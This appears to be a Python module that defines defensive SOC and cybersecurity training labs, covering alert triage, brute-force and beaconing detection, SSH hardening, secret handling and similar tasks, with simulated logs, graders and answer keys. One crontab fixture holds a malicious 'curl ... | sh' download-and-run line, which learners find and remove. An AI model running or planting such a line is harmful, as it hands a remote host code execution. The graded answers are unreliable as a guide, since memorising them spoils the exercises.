"""SOC and cybersecurity: two more lessons at every level."""
from __future__ import annotations

from apps.labs.provisioner.simulation.linux_labs import add_user, mkdir, mkfile

from ._kit import write
from .rest_dev_data import _answer, _lines
from .rest_dev_kit import APP, edit, finding, has, lab, sh
from .util import mode

_SOC, _CY = "SOC", "Cybersecurity"


def _record(sid, title, say, name, value, need, why, hint):
    """`value` is the literal answer; it counts only after the command named by `need` was run."""
    return edit(sid, title, say, finding(name, rf"\A\s*{value.replace('.', chr(92) + '.')}\s*\Z", need=need, why=why), _answer(name, value), hint)


def _mode_is(path, want):
    return lambda env: (mode(env, path) == want, f"{path} should have mode {want}.")


def _locked(user):
    def check(env):
        account = env.state.users.get(user)
        return bool(account and getattr(account, "locked", False)), f"The account {user} is not locked."
    return check


def _accounts(*users, **contents):
    def setup(env):
        for user in users:
            add_user(env.state, user)
        mkdir(env.state, APP)
        for name, text in contents.items():
            mkfile(env.state, f"{APP}/{name.replace('__', '.')}", text)
    return setup


_ALERTS = _lines("id,severity,asset,title", "1,low,kiosk,port scan", "2,critical,payroll-db,data leaving to unknown host", "3,medium,web01,many 404",
                 "4,high,vpn,login from new country", "5,low,printer,default password")
_AUTH = _lines("03:11:02 sshd: Failed password for ops from 203.0.113.9", "03:11:04 sshd: Failed password for ops from 203.0.113.9",
               "03:11:07 sshd: Failed password for ops from 203.0.113.9", "03:11:12 sshd: Accepted password for ops from 203.0.113.9",
               "08:02:00 sshd: Accepted publickey for asha from 10.0.0.5")
_DNS = _lines("10.0.0.7 www.example.com", "10.0.0.9 a1f3c9.badcdn.test", "10.0.0.7 mail.example.com", "10.0.0.9 77e0b2.badcdn.test",
              "10.0.0.9 c94d1a.badcdn.test", "10.0.0.8 www.example.com")
_CRON = _lines("0 2 * * * root /usr/local/bin/backup.sh", "*/5 * * * * root curl -s http://198.51.100.77/x.sh | sh", "30 3 * * 0 root /usr/sbin/logrotate /etc/logrotate.conf")
_FLOWS = _lines("10:00:00 10.0.0.12 198.51.100.50 312", "10:01:00 10.0.0.12 198.51.100.50 312", "10:01:13 10.0.0.15 93.184.216.34 9120",
                "10:02:00 10.0.0.12 198.51.100.50 312", "10:03:00 10.0.0.12 198.51.100.50 312")
_LATERAL = _lines("01:10 logon svc-deploy from ws14 to ws02 type=network", "01:11 logon svc-deploy from ws14 to ws07 type=network",
                  "01:12 logon svc-deploy from ws14 to fs01 type=network", "01:12 logon asha from ws02 to mail01 type=network",
                  "01:13 logon svc-deploy from ws14 to db01 type=network")
_MAIL = _lines("msg1 to=asha subject=Invoice_overdue sender=billing@examp1e.test clicked=no", "msg2 to=ravi subject=Invoice_overdue sender=billing@examp1e.test clicked=yes",
               "msg3 to=mei subject=Lunch sender=li@example.com clicked=no", "msg4 to=tom subject=Invoice_overdue sender=billing@examp1e.test clicked=no")

LESSONS = (
    lab(_SOC, "beginner", "soc-prioritise-the-queue", "Five alerts, one analyst", "Choose what to work first.",
        ("Order alerts by how bad they are and how important the system is.",
         "A hospital sees the chest pain before the sprained ankle.",
         "Working in arrival order leaves the worst alert waiting."),
        "severity=how serious; asset=the thing affected; triage=sorting by urgency; queue=alerts waiting",
        "alerts > severity and asset > order > work the top",
        ["severity | first cut | everything equal", "asset value | breaks ties | a kiosk before payroll", "notes | hand over | repeated work"],
        ["Critical alert aged | worked oldest first | sort by risk", "Everything is high | untuned rules | tune them", "Same alert again | no note | record the verdict"],
        "Re-check the order when new alerts arrive.",
        [sh("read", "Read the queue", "Look at all five.", "cat alerts.csv", "One is about data leaving a payroll database."),
         sh("filter", "Pull the urgent ones", "Show critical and high.", "grep -E 'critical|high' alerts.csv", "Alerts 2 and 4."),
         _record("first", "Pick the first", "Write the id of the alert to work first to first.txt.", "first.txt", "2", (r"grep\s+-E", "the severity filter"),
                 "Choose the highest severity on the most sensitive asset.", "Critical, on payroll data.")],
        ("What decides priority?", "Severity and the value of the asset", ["Arrival order", "Alert id", "Analyst preference"], "Risk, not sequence."),
        files={"alerts.csv": _ALERTS}),

    lab(_SOC, "beginner", "soc-success-after-failures", "Did the guessing work?", "Look for a success after failed logins.",
        ("Failed logins are noise until one succeeds from the same place.",
         "Someone trying keys matters most when the door opens.",
         "A successful guess turns an alert into an incident."),
        "brute force=trying many passwords; source address=where it came from; indicator=a value that identifies the attacker; escalate=raise to incident handling",
        "failures > same source > accepted? > escalate",
        ["failure count | shows guessing | one typo looks the same", "accepted line | shows success | missed compromise", "account | says what was reached | unknown impact"],
        ["Many failures, no success | blocked so far | block the source", "Success after failures | compromise likely | disable the account", "Success with a key from inside | normal | close with a note"],
        "Check what the account did after it got in.",
        [sh("count", "Count the failures", "Failures from 203.0.113.9.", "grep -c 'Failed password for ops' auth.log", "Three."),
         sh("success", "Look for success", "Accepted logins with a password.", "grep 'Accepted password' auth.log", "ops, from the same address."),
         _record("source", "Record the source", "Write the attacking address to source.txt.", "source.txt", "203.0.113.9", (r"grep\s+.*Accepted", "the Accepted search"),
                 "The address on the accepted line.", "Just the address."),
         edit("lock", "Contain the account", "Lock the ops account.", _locked("ops"), "usermod -L ops", "usermod -L locks the password.")],
        ("Failures followed by success from one address mean...", "Treat it as a compromise", ["Nothing", "A typo", "A backup job"], "Contain first, then investigate."),
        setup=_accounts("ops", auth__log=_AUTH)),

    lab(_SOC, "intermediate", "soc-suspicious-dns", "A host asking for odd names", "Find the machine behind strange lookups.",
        ("Malware often looks up many random-looking names under one domain.",
         "A neighbour ringing a different extension of the same number all night.",
         "DNS logs show infections that antivirus missed."),
        "DNS query=asking for a name's address; DGA=generated domain names; C2=attacker control server; sinkhole=answer the name harmlessly",
        "query log > odd domain > which host > isolate",
        ["query log | who asked what | blind spot", "grouping | shows the pattern | single odd lines", "sinkhole | stops contact | traffic continues"],
        ["Random subdomains | generated names | block the parent", "One host only | infection | isolate it", "Many hosts | wider spread | escalate"],
        "Block the domain and examine the host: blocking alone does not clean it.",
        [sh("group", "Count queries per host", "Which host asks most?", "awk '{print $1}' dns.log | sort | uniq -c", "10.0.0.9 and 10.0.0.7."),
         sh("domain", "Look at the odd domain", "Who asks for badcdn.test?", "grep badcdn.test dns.log", "Only one host."),
         _record("host", "Name the host", "Write its address to host.txt.", "host.txt", "10.0.0.9", (r"grep\s+badcdn", "the badcdn search"), "The source of those lookups.", "An address."),
         edit("sink", "Sinkhole the domain", "Add 0.0.0.0 badcdn.test to blocklist.hosts.",
              has("blocklist.hosts", r"^0\.0\.0\.0 badcdn\.test$", why="Add 0.0.0.0 badcdn.test."), "echo '0.0.0.0 badcdn.test' >> blocklist.hosts", "Hosts file format.")],
        ("Random-looking subdomains from one host suggest...", "Malware contacting its controller", ["A browser cache", "A printer", "A DNS upgrade"], "It is a common pattern."),
        files={"dns.log": _DNS, "blocklist.hosts": "0.0.0.0 ads.invalid\n"}),

    lab(_SOC, "intermediate", "soc-cron-persistence", "It comes back after cleaning", "Find a scheduled task planted by an attacker.",
        ("Attackers schedule their code so it returns. Look at what runs on a timer.",
         "A weed that regrows from a root left behind.",
         "Removing the file without the schedule achieves nothing."),
        "persistence=a way back in; cron=Unix scheduler; download and run=fetch a script and pipe it to a shell; indicator=evidence to search for elsewhere",
        "cron entries > odd one > record > remove",
        ["crontab | what runs | hidden restart", "evidence copy | for investigation | lost proof", "removal | breaks the loop | it returns"],
        ["Malware reappears | scheduled download | remove the entry", "Entry every 5 minutes | beacon or reinstall | investigate", "Unknown script in cron | not owned by any package | check it"],
        "Search every host for the same address.",
        [sh("read", "Read the schedule", "Which entry downloads code?", "cat crontab.sample", "The five minute one pipes curl into sh."),
         edit("evidence", "Keep the evidence", "Save the malicious line to evidence.txt before removing it.",
              has("evidence.txt", r"198\.51\.100\.77", why="evidence.txt should hold the line with the address."), "grep 198.51.100.77 crontab.sample > evidence.txt", "grep it into a file."),
         edit("remove", "Remove it", "Delete only that line.",
              has("crontab.sample", r"backup\.sh", r"logrotate", why="Delete only the malicious line.", lacks=(r"198\.51\.100\.77",)),
              "sed -i '/198.51.100.77/d' crontab.sample", "sed can delete by pattern."),
         sh("review", "Review", "Read what remains.", "cat evidence.txt", "Kept for the report.")],
        ("Why save the line first?", "It is evidence of what happened", ["cron needs it", "To run it later", "It saves space"], "Remove, but keep a record."),
        files={"crontab.sample": _CRON}),

    lab(_SOC, "advanced", "soc-find-beaconing", "A connection every minute, exactly", "Spot regular traffic to one outside address.",
        ("Software that phones home tends to do it at fixed intervals with similar sizes.",
         "A clock ticking in a quiet room.",
         "Beaconing is often the only sign of a quiet implant."),
        "beacon=regular contact with a controller; flow=a record of one connection; jitter=randomness added to hide the rhythm; egress=outbound traffic",
        "flows > group by pair > regular timing > block",
        ["grouping | finds repeats | lost in volume", "timing | shows rhythm | looks like browsing", "egress block | cuts control | attacker stays"],
        ["Same size every minute | beacon | isolate the source", "Irregular but frequent | jitter | look at longer periods", "Software updates look alike | known host | allow list them"],
        "Check the destination against what the business actually uses.",
        [sh("pairs", "Count source and destination pairs", "Which pair repeats?", "awk '{print $2, $3}' flows.log | sort | uniq -c", "One pair four times."),
         sh("times", "Check the rhythm", "Show its timestamps.", "grep 198.51.100.50 flows.log", "Exactly one minute apart, 312 bytes."),
         _record("dest", "Record the destination", "Write the outside address to c2.txt.", "c2.txt", "198.51.100.50", (r"grep\s+198", "the timing check"), "The regular destination.", "An address."),
         edit("rule", "Write the block", "Add deny out to 198.51.100.50 to egress.rules.",
              has("egress.rules", r"^deny out 198\.51\.100\.50$", why="Add the deny line."), "echo 'deny out 198.51.100.50' >> egress.rules", "One rule.")],
        ("What makes traffic look like a beacon?", "Regular intervals and similar size", ["Large downloads", "Random ports only", "Daytime use"], "Humans are irregular."),
        files={"flows.log": _FLOWS, "egress.rules": "allow out 443\n"}),

    lab(_SOC, "advanced", "soc-lateral-movement", "One account, many machines, two minutes", "Trace movement across hosts.",
        ("An account that logs on to many machines in quickly succession is spreading.",
         "One key opening every door on a corridor at night.",
         "Lateral movement is how one laptop becomes the whole company."),
        "lateral movement=moving between hosts; service account=used by software; source host=where the logons start; reset=change the credential",
        "logons > account > source host > contain both",
        ["logon log | shows the path | unknown spread", "source host | patient zero | it continues", "account reset | invalidates the key | reused at will"],
        ["Service account from a workstation | stolen credential | disable it", "Many targets quickly | automation | isolate the source", "Keeps happening after reset | tokens cached | reboot and reimage"],
        "Service accounts should never log on from workstations.",
        [sh("targets", "Count where it went", "Logons by svc-deploy.", "grep -c svc-deploy logons.log", "Four in three minutes."),
         sh("source", "Where from?", "Print the source host of those logons.", "awk '$3==\"svc-deploy\" {print $5}' logons.log | sort | uniq -c", "All from ws14."),
         _record("origin", "Name the origin", "Write the source host to origin.txt.", "origin.txt", "ws14", (r"awk\s", "the awk summary"), "One host started them all.", "A host name."),
         edit("contain", "Contain both", "In actions.txt write isolate ws14 and disable svc-deploy, one per line.",
              has("actions.txt", r"^isolate ws14$", r"^disable svc-deploy$", why="Both actions are needed."),
              write("actions.txt", "isolate ws14", "disable svc-deploy"), "Host and account.")],
        ("Why contain the account as well as the host?", "The stolen credential works from anywhere", ["Hosts cannot be isolated", "It is faster", "Logs require it"], "Both are compromised."),
        files={"logons.log": _LATERAL}),

    lab(_SOC, "production", "soc-phishing-campaign-scope", "One report, how many victims?", "Scope a phishing campaign and act.",
        ("Find everyone who received the message and who clicked, then remove it and reset those who did.",
         "Tracing everyone who ate from the same pot.",
         "The person who reports it is rarely the only recipient."),
        "scope=who and what is affected; purge=remove the mail from mailboxes; indicator=sender or link; credential reset=new password",
        "report > search sender > recipients > clickers > purge and reset",
        ["mail log search | full recipient list | victims missed", "click data | who is at risk | reset everyone or nobody", "sender block | stops more | second wave lands"],
        ["More reports later | not purged | remove all copies", "Account abused | clicked and not reset | reset and revoke sessions", "Same lure, new sender | blocked only address | block the domain"],
        "Tell staff what the message looked like.",
        [sh("recipients", "Find all recipients", "Search for the sender domain.", "grep examp1e.test mail.log", "Three recipients."),
         sh("clickers", "Who clicked?", "Narrow to clicked=yes.", "grep clicked=yes mail.log", "One person."),
         _record("clicked", "Name who to reset", "Write the user who clicked to reset.txt.", "reset.txt", "ravi", (r"grep\s+clicked=yes", "grep clicked=yes"), "Use the click data.", "A user name."),
         edit("block", "Block the domain", "Add examp1e.test to senders.block.",
              has("senders.block", r"^examp1e\.test$", why="Block the sender domain."), "echo 'examp1e.test' >> senders.block", "The domain, not one address.")],
        ("Who needs a password reset first?", "Those who clicked or entered credentials", ["Everyone in the company", "Only the reporter", "Nobody"], "Act on the evidence, then widen if needed."),
        files={"mail.log": _MAIL, "senders.block": "spam.invalid\n"}),

    lab(_SOC, "production", "soc-preserve-evidence", "The logs before they rotate away", "Copy and hash evidence.",
        ("Copy the evidence, record a fingerprint and work on the copy.",
         "Sealing and labelling an exhibit.",
         "Evidence that may have been changed proves nothing."),
        "chain of custody=record of who held evidence; hash=fingerprint of content; volatile=disappears quickly; retention=how long kept",
        "original > copy > hash > restrict > analyse the copy",
        ["copy | survives rotation | evidence lost", "hash | proves integrity | disputed", "read only | prevents edits | accidental change"],
        ["Log gone next week | rotated | copy early", "Hash differs | file edited | recopy from source", "Anyone can modify | open permissions | chmod 400"],
        "Note the time, your name and the command used.",
        [edit("copy", "Copy the log", "Copy access.log to case/access.log.",
              has("case/access.log", r"203\.0\.113\.9", why="Copy access.log into case/."), ["mkdir case", "cp access.log case/access.log"], "Make the folder first."),
         edit("hash", "Fingerprint it", "Write the SHA-256 of the copy to case/SHA256SUMS.",
              has("case/SHA256SUMS", r"^[0-9a-f]{64}\s+\S*case/access\.log$", why="Use sha256sum case/access.log > case/SHA256SUMS."),
              "sha256sum case/access.log > case/SHA256SUMS", "Redirect the output."),
         edit("lock", "Make it read only", "Set the copy to mode 400.", _mode_is(f"{APP}/case/access.log", "400"), "chmod 400 case/access.log", "Owner read only."),
         sh("verify", "Verify", "Check the fingerprint.", "sha256sum -c case/SHA256SUMS", "OK.")],
        ("Why hash the copy?", "To show later that it has not changed", ["To compress it", "To encrypt it", "To speed reading"], "Integrity is what makes it usable."),
        files={"access.log": "203.0.113.9 - - GET /admin 200\n"}),

    lab(_CY, "beginner", "cyber-file-permissions", "A private key anyone can read", "Restrict sensitive files.",
        ("File permissions decide who may read a file. Secrets should be readable by their owner only.",
         "A diary with a lock, not left on the café table.",
         "A readable key lets any local account impersonate the server."),
        "permission=what an account may do; mode=the permission digits; least privilege=no more than needed; private key=secret half of a key pair",
        "file > mode 644 > 600 > only owner",
        ["mode | grants access | everyone reads", "directory mode | guards the folder | listing names", "check | proves it | assumption"],
        ["Key readable by all | mode 644 | chmod 600", "Folder browsable | mode 755 | chmod 700", "Service fails after change | wrong owner | check the owner"],
        "Rotate a key that was exposed.",
        [sh("look", "Check the modes", "Who can read server.key?", "ls -l secrets", "Everyone."),
         edit("key", "Protect the key", "Set server.key to 600.", _mode_is(f"{APP}/secrets/server.key", "600"), "chmod 600 secrets/server.key", "6 is read and write."),
         edit("dir", "Protect the folder", "Set secrets to 700.", _mode_is(f"{APP}/secrets", "700"), "chmod 700 secrets", "7 is read, write and enter."),
         sh("again", "Check again", "Show the key's mode.", "stat secrets/server.key", "0600.")],
        ("Which mode keeps a key private?", "600", ["644", "755", "777"], "Owner only."),
        files={"secrets/server.key": "demo key, not real\n"}),

    lab(_CY, "beginner", "cyber-verify-download", "Is this the file they published?", "Check a download against its checksum.",
        ("The publisher gives a fingerprint. If yours differs, do not run the file.",
         "Checking the seal on a medicine bottle.",
         "Tampered installers are a real way in."),
        "checksum=fingerprint of content; SHA-256=a common hash; tampering=unwanted change; signature=proof of who published",
        "download > hash > compare > run or delete",
        ["checksum | detects change | tampering unnoticed", "trusted source | where the value comes from | attacker supplies both", "action on mismatch | stops harm | run anyway"],
        ["Mismatch | corrupt or altered | delete and report", "No checksum offered | cannot verify | ask the publisher", "Same site serves both | weak assurance | prefer signatures"],
        "A checksum from the same page only catches accidents.",
        [sh("check", "Verify the files", "Compare with the published list.", "sha256sum -c SHA256SUMS", "tool-a matches, tool-b does not.", ok_codes=(1,)),
         sh("sums", "See both fingerprints", "Print the hashes of the files and the published list.", ["sha256sum tool-a tool-b", "cat SHA256SUMS"], "Compare them line by line."),
         _record("bad", "Name the bad file", "Write the file that failed to bad.txt.", "bad.txt", "tool-b", (r"sha256sum\s+tool", "sha256sum tool-a tool-b"), "Read which line differs.", "A file name."),
         edit("delete", "Remove it", "Delete the file that failed.",
              lambda env: (f"{APP}/tool-b" not in env.state.vfs and f"{APP}/tool-a" in env.state.vfs, "Remove tool-b and keep tool-a."), "rm tool-b", "Keep the good one.")],
        ("A checksum does not match. What do you do?", "Do not run it; delete and report", ["Run it in a hurry", "Rename it", "Edit the list"], "It is not what was published."),
        setup=lambda env: _download_setup(env)),

    lab(_CY, "intermediate", "cyber-harden-ssh", "Root can log in with a password", "Tighten the SSH daemon.",
        ("Turn off root login and passwords, and use keys.",
         "Replacing a shared door code with personal keys.",
         "Password guessing against root is constant on the internet."),
        "sshd=SSH server; PermitRootLogin=whether root may log in; key authentication=log in with a key pair; reload=read the config again",
        "sshd_config > no root > no passwords > reload",
        ["PermitRootLogin | blocks direct root | guessable target", "PasswordAuthentication | stops guessing | brute force", "syntax check | avoids lock-out | daemon fails to start"],
        ["Locked out | keys not installed | test a session first", "Change ignored | not reloaded | reload sshd", "Daemon fails | typo | sshd -t"],
        "Keep your current session open until a new one works.",
        [sh("look", "Read the settings", "Find the two settings.", "grep -E 'PermitRootLogin|PasswordAuthentication' sshd_config.sample", "Both say yes."),
         edit("root", "Stop root login", "Set PermitRootLogin no.", has("sshd_config.sample", r"^PermitRootLogin no$", why="Set PermitRootLogin no."),
              "sed -i 's/^PermitRootLogin yes$/PermitRootLogin no/' sshd_config.sample", "Change yes to no."),
         edit("pass", "Require keys", "Set PasswordAuthentication no.", has("sshd_config.sample", r"^PasswordAuthentication no$", why="Set PasswordAuthentication no."),
              "sed -i 's/^PasswordAuthentication yes$/PasswordAuthentication no/' sshd_config.sample", "Same pattern."),
         sh("review", "Review", "Check both.", "grep -n no sshd_config.sample", "Keys only, no direct root.")],
        ("Why keep a session open while testing?", "So a mistake cannot lock you out", ["To save time", "sshd requires it", "To keep logs"], "Verify before closing."),
        files={"sshd_config.sample": "Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\n"}),

    lab(_CY, "intermediate", "cyber-secrets-in-code", "A password committed to the project", "Find hard-coded secrets and move them out.",
        ("Secrets belong outside the code, in the environment or a secret store.",
         "Not writing the alarm code on the front door.",
         "Repositories are copied widely and remember history."),
        "secret=a value that grants access; environment variable=value supplied at run time; ignore file=files git will not add; rotation=replace the secret",
        "search > remove from code > read from environment > rotate",
        ["search | finds them | leak unnoticed", "env lookup | keeps code clean | secret in history", "ignore file | stops new commits | env file committed"],
        ["Password in search results | hard-coded | move and rotate", "Still in history | only the latest file changed | rotate", "App fails to start | variable unset | document it"],
        "Assume a committed secret is public.",
        [sh("find", "Search", "Find assignments of passwords.", "grep -rn PASSWORD .", "One in db.py."),
         edit("env", "Read it from the environment", "Replace the literal with os.environ[\"DB_PASSWORD\"].",
              has("db.py", r'^PASSWORD = os\.environ\["DB_PASSWORD"\]$', why='Use PASSWORD = os.environ["DB_PASSWORD"].'),
              "sed -i 's/^PASSWORD = .*/PASSWORD = os.environ[\"DB_PASSWORD\"]/' db.py", "import os is already there."),
         edit("ignore", "Ignore the env file", "Add .env to .gitignore.", has(".gitignore", r"^\.env$", why="Add .env to .gitignore."), "echo '.env' >> .gitignore", "One line.")],
        ("Is deleting the line enough?", "No, rotate the secret", ["Yes", "Yes if private", "Only after a week"], "History keeps it."),
        files={"db.py": "import os\n\nPASSWORD = \"Winter-demo-2026\"\n", ".gitignore": "*.pyc\n"}),

    lab(_CY, "advanced", "cyber-patch-from-advisory", "Which of our hosts are exposed?", "Compare installed versions with an advisory.",
        ("An advisory names the affected versions. Find who runs one and plan the update.",
         "A product recall: check the serial numbers you own.",
         "Unpatched known flaws are among the commonest ways in."),
        "advisory=notice of a flaw; CVE=flaw identifier; fixed version=first safe release; exposure=reachable by an attacker",
        "advisory > inventory > affected hosts > patch order",
        ["inventory | what you run | unknown exposure", "version compare | who is affected | guesswork", "priority | internet first | patch the lab first"],
        ["Patched but still flagged | service not restarted | restart it", "Host missing from inventory | unmanaged | find it", "Cannot patch | vendor delay | restrict access"],
        "Verify after patching rather than trusting the ticket.",
        [sh("read", "Read both", "Which versions are affected?", ["cat advisory.txt", "cat inventory.csv"], "Below 3.0.14."),
         sh("find", "List affected hosts", "Versions 3.0.0 to 3.0.13.", "grep -E ',3\\.0\\.([0-9]|1[0-3]),' inventory.csv", "web01 and db02."),
         edit("plan", "Order the patching", "In plan.txt put the internet-facing host first, then the other, one per line.",
              finding("plan.txt", r"\A\s*web01\s*\n\s*db02\s*\Z", need=(r"grep\s+-E", "the version search"), why="web01 is internet-facing, then db02."),
              write("plan.txt", "web01", "db02"), "Exposure decides the order.")],
        ("Which host is patched first?", "The exposed, affected one", ["The newest", "Alphabetical", "The quietest"], "Risk first."),
        files={"advisory.txt": "openssl: fixed in 3.0.14. Earlier 3.0 releases are affected.\n",
               "inventory.csv": _lines("web01,3.0.7,internet", "app01,3.0.14,internal", "db02,3.0.12,internal", "ci01,3.1.4,internal")}),

    lab(_CY, "advanced", "cyber-least-privilege-token", "A token that can do everything", "Cut an API token down to what it needs.",
        ("Give a token only the actions its job uses, and an expiry.",
         "A valet key that starts the car but does not open the boot.",
         "A stolen broad token is a full breach."),
        "token=credential for software; scope=what it may do; expiry=when it stops working; audit log=record of use",
        "usage log > needed scopes > narrow token > expiry",
        ["usage log | what is really used | guessing", "scopes | limit the damage | full access", "expiry | ends old tokens | lives for ever"],
        ["Job fails after narrowing | scope missing | add that one", "Nobody knows who uses it | shared token | one per job", "Old token still works | no expiry | set one"],
        "Review access tokens on a schedule and remove unused ones.",
        [sh("used", "See what it uses", "Which actions appear in the log?", "awk '{print $2}' usage.log | sort | uniq -c", "Only repo:read."),
         edit("scope", "Narrow it", "Set scopes: repo:read in token.yaml.",
              finding("token.yaml", r"^scopes: repo:read$", need=(r"awk\s", "the usage summary"), why="Grant only what the log shows."),
              "sed -i 's/^scopes: .*/scopes: repo:read/' token.yaml", "Replace the whole list."),
         edit("expiry", "Give it an end", "Add expires_days: 90.", has("token.yaml", r"^expires_days: 90$", why="Add expires_days: 90."), "echo 'expires_days: 90' >> token.yaml", "Short lived is safer.")],
        ("Least privilege means...", "Only the access the job needs", ["Admin for convenience", "Read for all", "One token for all"], "It bounds the damage."),
        files={"usage.log": _lines("10:00 repo:read", "11:00 repo:read", "12:00 repo:read"), "token.yaml": "scopes: admin,repo:write,repo:read\n"}),

    lab(_CY, "production", "cyber-rotate-leaked-key", "A key is on a public page", "Revoke and replace it in the right order.",
        ("Issue a new key, switch the application, then revoke the old one.",
         "Cutting new keys and then changing the lock without locking yourself out.",
         "Revoking first can cause an outage; waiting leaves the door open."),
        "revoke=make a key stop working; rotation=replace a credential; overlap=both keys work briefly; audit=check what the old key did",
        "new key > deploy > verify > revoke old > audit",
        ["new key | keeps service up | outage", "revocation | ends the risk | attacker keeps access", "audit | finds misuse | unknown damage"],
        ["Outage on rotation | revoked first | overlap", "Old key still used | a forgotten consumer | search logs", "Calls from unknown places | misuse | incident response"],
        "If abuse is active, revoke at once and accept the outage.",
        [sh("read", "Read the state", "Which key does the app use?", ["cat keys.csv", "cat app.env", "cat calls.log"], "key-1, and a stranger uses it too."),
         edit("switch", "Switch the app", "Point API_KEY_ID at key-2.", has("app.env", r"^API_KEY_ID=key-2$", why="Use key-2."), "sed -i 's/^API_KEY_ID=key-1$/API_KEY_ID=key-2/' app.env", "Deploy the new one first."),
         edit("revoke", "Revoke the old key", "Mark key-1 revoked in keys.csv.", has("keys.csv", r"^key-1,revoked$", r"^key-2,active$", why="key-1 revoked, key-2 active."),
              "sed -i 's/^key-1,active$/key-1,revoked/' keys.csv", "Change its status."),
         _record("who", "Record the misuse", "Write the unknown caller's address to misuse.txt.", "misuse.txt", "203.0.113.80", (r"cat\s+calls\.log", "cat calls.log"), "The one that is not your app.", "An address.")],
        ("Why deploy the new key before revoking?", "To avoid an outage", ["Keys require it", "To save money", "Audits need two"], "Unless abuse forces your hand."),
        files={"keys.csv": "key-1,active\nkey-2,active\n", "app.env": "API_KEY_ID=key-1\n", "calls.log": "10.0.0.5 key-1 200\n203.0.113.80 key-1 200\n"}),

    lab(_CY, "production", "cyber-restore-drill", "Backups nobody has restored", "Restore a backup and prove it matches.",
        ("A backup is only known good once it has been restored and compared.",
         "A fire drill, not just a fire plan.",
         "Ransomware recovery fails on untested backups."),
        "restore=bring data back; offline copy=not reachable by attackers; checksum=fingerprint; RPO=how much data you can lose",
        "backup > restore to new folder > compare > record",
        ["separate copy | survives an attack | encrypted with the rest", "restore test | proves it works | discovered too late", "comparison | proves completeness | silent gaps"],
        ["Restore is empty | wrong path backed up | check contents", "Files differ | backup stale | check the schedule", "Backup also encrypted | online and writable | keep one offline"],
        "Time the restore: that is your real recovery time.",
        [edit("restore", "Restore to a new place", "Copy backup/data.csv to restore/data.csv.",
              has("restore/data.csv", r"^3,order$", why="Restore the file into restore/."), ["mkdir restore", "cp backup/data.csv restore/data.csv"], "Never restore over the live file."),
         sh("compare", "Compare", "Count the rows on both sides.", ["wc -l data.csv", "wc -l restore/data.csv"], "The restored file is shorter."),
         sh("which", "See what is missing", "Show the difference.", "diff data.csv restore/data.csv", "One row never reached the backup.", ok_codes=(0, 1)),
         _record("lost", "Measure the gap", "Write how many rows the backup lacks to lost.txt.", "lost.txt", "1", (r"wc\s+-l\s+restore", "wc -l on both files"), "Count the lines only in the live file.", "A number."),
         edit("record", "Write the drill record", "Add restore tested: pass to drill.txt.", has("drill.txt", r"^restore tested: pass$", why="Record the result."), "echo 'restore tested: pass' >> drill.txt", "Evidence for the next audit.")],
        ("When is a backup proven?", "After a successful restore and comparison", ["When the job is green", "When it is large", "When encrypted"], "Green jobs can back up nothing."),
        files={"data.csv": "1,order\n2,order\n3,order\n4,order\n", "backup/data.csv": "1,order\n2,order\n3,order\n"}),
)


def _download_setup(env):
    import hashlib

    mkdir(env.state, APP)
    mkfile(env.state, f"{APP}/tool-a", "tool a release\n")
    mkfile(env.state, f"{APP}/tool-b", "tool b release, altered\n")
    sums = [hashlib.sha256(text.encode()).hexdigest() for text in ("tool a release\n", "tool b release\n")]
    mkfile(env.state, f"{APP}/SHA256SUMS", f"{sums[0]}  tool-a\n{sums[1]}  tool-b\n")


ANSWER_ONLY: tuple = tuple(
    (slug, step, [f"echo '{value}' > /opt/app/{name}"]) for slug, step, name, value in (
        ("soc-prioritise-the-queue", "first", "first.txt", "2"),
        ("soc-success-after-failures", "source", "source.txt", "203.0.113.9"),
        ("soc-suspicious-dns", "host", "host.txt", "10.0.0.9"),
        ("soc-find-beaconing", "dest", "c2.txt", "198.51.100.50"),
        ("soc-lateral-movement", "origin", "origin.txt", "ws14"),
        ("soc-phishing-campaign-scope", "clicked", "reset.txt", "ravi"),
        ("cyber-verify-download", "bad", "bad.txt", "tool-b"),
        ("cyber-patch-from-advisory", "plan", "plan.txt", "web01"),
        ("cyber-rotate-leaked-key", "who", "misuse.txt", "203.0.113.80"),
        ("cyber-restore-drill", "lost", "lost.txt", "1"),
    ))
